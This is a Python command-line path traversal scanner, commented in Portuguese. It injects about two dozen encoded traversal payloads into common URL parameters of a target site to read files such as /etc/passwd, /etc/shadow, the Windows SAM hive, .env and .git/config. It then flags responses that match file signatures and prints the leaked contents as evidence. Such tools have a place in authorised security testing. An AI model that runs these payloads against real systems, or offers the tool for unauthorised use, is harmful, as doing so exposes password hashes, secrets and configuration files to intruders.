#!/usr/bin/env python3
"""
Path Traversal Scanner
Testa vulnerabilidades de directory traversal
"""

import requests
import re
from urllib.parse import urlparse, urljoin, quote, unquote
from concurrent.futures import ThreadPoolExecutor, as_completed

class Colors:
    RESET = '\033[0m'
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'

class PathTraversalScanner:
    def __init__(self, base_url, threads=10, timeout=5):
        """
        Inicializa o scanner de path traversal
        
        Args:
            base_url: URL base
            threads: Número de threads
            timeout: Timeout para requisições
        """
        self.base_url = base_url.rstrip('/')
        self.threads = threads
        self.timeout = timeout
        self.vulnerabilities = []
        
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # Payloads de path traversal
        self.setup_payloads()
    
    def setup_payloads(self):
        """Configura payloads de path traversal"""
        # Unix/Linux payloads
        unix_payloads = [
            "../../../etc/passwd",
            "....//....//....//etc/passwd",
            "..%2F..%2F..%2Fetc%2Fpasswd",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "..%252f..%252f..%252fetc%252fpasswd",
            "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
            "../../../etc/shadow",
            "../../../etc/hosts",
            "../../../proc/version",
            "../../../proc/self/environ",
        ]
        
        # Windows payloads
        windows_payloads = [
            "..\\..\\..\\windows\\system32\\config\\sam",
            "..%5c..%5c..%5cwindows%5csystem32%5cconfig%5csam",
            "..%255c..%255c..%255cwindows%255csystem32%255cconfig%255csam",
            "..%c1%9c..%c1%9c..%c1%9cwindows%c1%9csystem32%c1%9cconfig%c1%9csam",
            "..\\..\\..\\windows\\win.ini",
            "..\\..\\..\\boot.ini",
            "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
        ]
        
        # Web application files
        web_payloads = [
            "../../../.htaccess",
            "../../../.env",
            "../../../config.php",
            "../../../config.inc.php",
            "../../../web.config",
            "../../../application.properties",
            "../../../.git/config",
            "../../../.svn/entries",
        ]
        
        self.payloads = unix_payloads + windows_payloads + web_payloads
    
    def test_path_traversal(self, url, param_name, payload):
        """Testa um payload de path traversal"""
        try:
            # Primeiro, obtém resposta baseline (sem payload)
            baseline_url = f"{url}?{param_name}=test"
            try:
                baseline_response = self.session.get(baseline_url, timeout=self.timeout, allow_redirects=False)
                baseline_text = baseline_response.text.lower()
                baseline_size = len(baseline_response.text)
            except:
                baseline_text = ""
                baseline_size = 0
            
            # Testa com payload
            test_url = f"{url}?{param_name}={quote(payload)}"
            response = self.session.get(test_url, timeout=self.timeout, allow_redirects=False)
            
            # Analisa resposta comparando com baseline
            if self.is_vulnerable(response, payload, baseline_text, baseline_size):
                return {
                    'url': test_url,
                    'param': param_name,
                    'payload': payload,
                    'status': response.status_code,
                    'response_size': len(response.text),
                    'evidence': self.extract_evidence(response.text)
                }
        except:
            pass
        
        return None
    
    def is_vulnerable(self, response, payload, baseline_text="", baseline_size=0):
        """Verifica se a resposta indica vulnerabilidade"""
        response_text = response.text.lower()
        response_size = len(response.text)
        
        # Se a resposta é idêntica à baseline, não é vulnerável
        if baseline_text and response_text == baseline_text:
            return False
        
        # Se a resposta é muito similar à baseline (diferença < 5%), provavelmente é a mesma página
        if baseline_size > 0:
            size_diff = abs(response_size - baseline_size) / baseline_size
            if size_diff < 0.05:  # Menos de 5% de diferença
                # Ainda pode ser vulnerável se tiver indicadores fortes
                pass
            else:
                # Resposta diferente - pode ser vulnerável, mas precisa verificar indicadores
                pass
        
        # Indicadores FORTES e ESPECÍFICOS de arquivo lido com sucesso
        strong_indicators = [
            # Unix/Linux - padrões muito específicos do /etc/passwd
            'root:x:0:0:root',
            'daemon:x:1:1:daemon',
            'bin:x:2:2:bin',
            'sys:x:3:3:sys',
            'nobody:x:',  # Formato específico de passwd
            'nologin',  # Shell específico
            '/bin/false',
            
            # /etc/shadow - formato específico
            'root:$',  # Hash de senha
            'root:!',  # Conta bloqueada
            
            # /proc/version - formato específico
            'linux version',
            'gcc version',
            '#1 smp',
            
            # Windows - padrões específicos
            '[boot loader]',
            'default=multi(0)disk(0)rdisk(0)partition(1)',
            '[fonts]',
            '[extensions]',
            
            # Web - padrões específicos
            'php_value ',
            'php_flag ',
            'deny from all',
            'allow from ',
            'database_password=',
            'secret_key=',
            'api_key=',
            'db_password=',
            'db_host=',
            
            # Git - padrões específicos
            '[core]',
            'repositoryformatversion',
            '[remote "origin"]',
            'url =',
            
            # SVN - padrões específicos
            'svn:wc:',
            'svn:entry',
        ]
        
        # Verifica indicadores FORTES primeiro
        for indicator in strong_indicators:
            if indicator in response_text:
                # Verificação adicional: não deve estar na baseline também
                if baseline_text and indicator in baseline_text:
                    continue
                # Não deve ser apenas uma página HTML genérica
                if not self.is_html_page(response_text):
                    return True
        
        # Verificações mais rigorosas para evitar falsos positivos
        if response.status_code == 200:
            # Verifica se parece ser conteúdo de arquivo do sistema
            # Não apenas se contém palavras do payload
            if self.looks_like_file_content(response_text, payload):
                # Não deve estar na baseline
                if baseline_text and not self.looks_like_file_content(baseline_text, payload):
                    return True
        
        return False
    
    def is_html_page(self, response_text):
        """Verifica se a resposta é uma página HTML genérica (não conteúdo de arquivo)"""
        html_indicators = [
            '<!doctype html>',
            '<html',
            '<head>',
            '<body>',
            '<script',
            '<meta',
            '<title>',
            'javascript:',
        ]
        
        # Se contém muitos indicadores HTML, provavelmente é página HTML normal
        html_count = sum(1 for indicator in html_indicators if indicator in response_text.lower())
        return html_count >= 3  # Se tem 3+ indicadores HTML, provavelmente é página HTML normal
    
    def looks_like_file_content(self, response_text, payload):
        """Verifica se o conteúdo parece ser de um arquivo do sistema"""
        # Verifica padrões específicos de arquivos do sistema
        
        # Para /etc/passwd - deve ter formato específico
        if 'etc/passwd' in payload.lower() or 'passwd' in payload.lower():
            # Deve ter formato de passwd: username:x:uid:gid:comment:home:shell
            if re.search(r'\w+:\w*:\d+:\d+:', response_text):
                return True
        
        # Para /etc/shadow - deve ter formato específico
        if 'etc/shadow' in payload.lower() or 'shadow' in payload.lower():
            # Deve ter formato de shadow: username:hash:...
            if re.search(r'\w+:\$[0-9a-z$./]+:', response_text):
                return True
        
        # Para /proc/version - deve ter formato específico
        if 'proc/version' in payload.lower():
            if 'linux version' in response_text and 'gcc version' in response_text:
                return True
        
        # Para arquivos de configuração web
        if any(ext in payload.lower() for ext in ['.htaccess', '.env', 'config.php']):
            # Deve ter formato de configuração (linhas com = ou :)
            config_lines = [line for line in response_text.split('\n') if '=' in line or ':' in line]
            if len(config_lines) >= 3:  # Pelo menos 3 linhas de configuração
                return True
        
        return False
    
    def extract_evidence(self, response_text):
        """Extrai evidência da vulnerabilidade"""
        # Tenta extrair linhas relevantes
        lines = response_text.split('\n')[:10]  # Primeiras 10 linhas
        evidence = '\n'.join(lines[:5])  # Primeiras 5 linhas como evidência
        
        # Limita tamanho
        if len(evidence) > 500:
            evidence = evidence[:500] + "..."
        
        return evidence
    
    def scan_url(self, url, params=None):
        """Escaneia uma URL para path traversal"""
        print(f"{Colors.BLUE}[*]{Colors.RESET} Escaneando: {url}")
        
        if not params:
            # Parâmetros comuns que podem ser vulneráveis
            params = ['file', 'path', 'page', 'include', 'doc', 'document', 'view', 'read', 'load', 'filename', 'name']
        
        vulnerabilities = []
        
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []
            
            for param in params:
                for payload in self.payloads[:20]:  # Limita a 20 payloads por parâmetro
                    future = executor.submit(self.test_path_traversal, url, param, payload)
                    futures.append(future)
            
            for future in as_completed(futures):
                try:
                    result = future.result()
                    if result:
                        vulnerabilities.append(result)
                        print(f"{Colors.RED}[!]{Colors.RESET} Vulnerável: {result['param']} = {result['payload']}")
                except Exception as e:
                    pass
        
        return vulnerabilities
    
    def scan(self, urls=None):
        """Executa scan de path traversal"""
        print(f"{Colors.BLUE}[*]{Colors.RESET} Iniciando Path Traversal Scan em: {self.base_url}")
        
        if not urls:
            urls = [self.base_url]
        
        all_vulnerabilities = []
        
        for url in urls:
            vulns = self.scan_url(url)
            all_vulnerabilities.extend(vulns)
        
        self.vulnerabilities = all_vulnerabilities
        
        print(f"{Colors.GREEN}[+]{Colors.RESET} Scan completo! {len(all_vulnerabilities)} vulnerabilidades encontradas")
        
        return all_vulnerabilities

def main():
    """Função principal para uso via CLI"""
    import argparse
    
    parser = argparse.ArgumentParser(description='Path Traversal Scanner')
    parser.add_argument('url', help='URL para testar')
    parser.add_argument('-t', '--threads', type=int, default=10, help='Número de threads')
    parser.add_argument('--timeout', type=int, default=5, help='Timeout em segundos')
    
    args = parser.parse_args()
    
    scanner = PathTraversalScanner(args.url, threads=args.threads, timeout=args.timeout)
    vulnerabilities = scanner.scan()
    
    if vulnerabilities:
        print(f"\n{Colors.RED}[!]{Colors.RESET} VULNERABILIDADES ENCONTRADAS:")
        for vuln in vulnerabilities:
            print(f"  Parâmetro: {vuln['param']}")
            print(f"  Payload: {vuln['payload']}")
            print(f"  URL: {vuln['url']}")
            print()

if __name__ == '__main__':
    main()

